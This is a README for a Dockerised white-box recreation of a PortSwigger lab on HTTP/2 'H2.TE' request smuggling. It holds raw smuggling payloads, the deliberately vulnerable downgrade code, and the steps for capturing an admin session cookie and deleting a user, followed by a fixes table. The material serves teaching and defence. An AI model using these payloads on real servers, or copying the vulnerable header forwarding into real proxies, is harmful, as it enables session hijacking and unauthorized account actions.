# Lab: Response queue poisoning via H2.TE request smuggling

> **PortSwigger Web Security Academy — PRACTITIONER** · white-box reimplementation (Python + real HTTP/2 front-end + Docker)
>
> **Original lab ID format:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** smuggle a request using `Transfer-Encoding: chunked` on an HTTP/2 request, poison the **response queue**, steal the admin's fresh session cookie, and delete `carlos`.

A hands-on, white-box recreation: the front-end is a **real HTTP/2 server**
(hyper-h2) that downgrades to HTTP/1.1 and forwards a `Transfer-Encoding:
chunked` header **verbatim** — the back-end dechunks, leaves the smuggled
bytes in the buffer, and they become the next request. Classic TE desync
reached through an HTTP/2 request.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

| Service | URL | What it runs |
|---|---|---|
| `frontend` | HTTP/2 only (h2c) on **:3800** | H2→H1 downgrade, TE copied verbatim |
| `backend` | internal (`backend:3001`) | admin `/admin`, `/admin/delete`, 404 `/x` endpoints, admin ghost login |

```bash
python tests/verify_h2te.py        # full chain (needs a Python with `h2`)
docker compose logs -f backend
```

---

## 2. The challenge

HTTP/2 has no `Transfer-Encoding` semantics — DATA frames delimit the body —
but a `Transfer-Encoding: chunked` **header** can still be placed on an H2
request. This front-end copies it down to HTTP/1.1 and appends the DATA frames
as the body:

```
POST /x HTTP/2
Host: academy.lvh.me:3800
Transfer-Encoding: chunked       ← copied verbatim

0                                ← (DATA frames) chunked terminator
                                  (DATA) smuggled next request

```

Downgraded:

```
POST /x HTTP/1.1
Host: …
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: …

```

The back-end dechunks: body ends at the `0` chunk, the smuggled `GET /x`
stays in the buffer and is executed as the **next request** on the shared
connection. Every second request therefore receives a 404 for *that*, and the
response queue holds an extra response — into which the admin's periodic
login 302 (with a fresh `Set-Cookie`) leaks. That cookie unlocks `/admin`.

---

## 3. Step-by-step solution (mirrors the official one)

### Step 1 — confirm the desync

```
POST /x HTTP/2
Host: academy.lvh.me:3800
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net
```

(terminate the smuggled request with `\r\n\r\n` after the Host header). Your
request receives its own 404; every *second* request receives the 404 of the
smuggled `GET /x` too.

### Step 2 — poison the response queue

Smuggle a **complete** request against a non-existent endpoint (always 404):

```
POST /x HTTP/2
Host: academy.lvh.me:3800
Transfer-Encoding: chunked

0

GET /x HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net

```

Then wait ~5 seconds and keep sending `GET /x`. Mostly you'll get your own
404; a **302 response** means you captured the admin's fresh post-login
session cookie:

```
fetch #N: 302   Set-Cookie: session=admin-…
```

(`If you receive 200s but can't catch a 302` — the official hint says send 10
ordinary requests to reset the connection and retry.)

### Step 3 — use the cookie

```
GET /admin HTTP/2
Cookie: session=admin-…
→ 200, admin panel

GET /admin/delete?username=carlos HTTP/2
Cookie: session=admin-…
→ 200 "carlos deleted!"
```

Reload `/` → solved banner.

---

## 4. White-box: what the vulnerable code actually looks like

All in [`frontend.py`](frontend.py) and [`backend.py`](backend.py).

**TE copied verbatim, DATA appended as body** (`frontend.py` → `downgrade`):

```python
for name, value in h1:
    req += f"{name}: {value}\r\n"      # "transfer-encoding: chunked" survives
return req.encode("latin-1") + b"\r\n" + body   # DATA frames = H1 body
```

The back-end (`http_io.py` → `read_chunked`) dechunks and stops at the
`0`-chunk; the buffered smuggled request is parsed next. Shared upstream +
one-response-per-request (same as the CRLF lab) turns the extra response into
a queue leak.

**Admin ghost** (`backend.py`): models the periodic admin login by injecting a
fresh `302 Set-Cookie: session=admin-…` onto every active upstream connection
every `ADMIN_INTERVAL` seconds — this is what gets queued and captured.

**Data flow of the attack:**

```
attacker (H2)
   │ POST /x  +  Transfer-Encoding: chunked
   │ DATA: "0\r\n\r\nGET /x HTTP/1.1\r\nHost: …\r\n\r\n"
   ▼
frontend downgrade → H1 request with TE:chunked + body
   ▼
backend dechunks at "0" → GET /x executes as the next request (404, queued)
   ▼  admin ghost 302 lands in the same queue every ~10s
attacker keeps sending GET /x → eventually receives the 302 + admin cookie
   ▼
GET /admin (cookie) → 200 → GET /admin/delete?username=carlos → solved
```

---

## 5. Notes and honesty

- **H2.TE is the HTTP/2 analogue of classic TE.CL/TE.TE desyncs** — the
  framing ambiguity is resurrected through the downgrade.
- hyper-h2 validates packet lengths like a correct stack; the build disables
  the Content-Length tracking hooks so the front-end behaves like the lab's
  ("downgrades HTTP/2 requests even if they have an ambiguous length").
- The admin is simulated via the ghost 302 generator; a fresh H2 client
  connection gives you a fresh upstream and clean queue state.

---

## 6. The fixes

| Layer | Vulnerable behaviour | Fix |
|---|---|---|
| Downgrade | `Transfer-Encoding` header survives into H1 | block/ignore H2 headers that have no H2 meaning (TE, CL inconsistencies) |
| Back-end | dechunks and leaves stray bytes in the buffer | read or close the body per RFC 7230 §3.3.3 |
| Upstream | shared connection, one-response-per-request | correlate responses to requests; close ambiguous connections |
| Auth | cleartext bearer cookie unlocks admin | TLS, session rotation, shortest expiry, origin-bound cookies |

---

## 7. Learning checklist

- [ ] Explain how a `Transfer-Encoding: chunked` H2 header becomes a chunked H1 request.
- [ ] Explain why the 0-chunk leaves the smuggled request buffered.
- [ ] Capture the admin's 302 `Set-Cookie` on the poisoned queue.
- [ ] Access `/admin` and delete `carlos` with the stolen cookie.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../README.md). Source: PortSwigger Web Security Academy — [Response queue poisoning via H2.TE request smuggling](https://portswigger.net/web-security/request-smuggling/http2/lab-h2-te-request-smuggling).*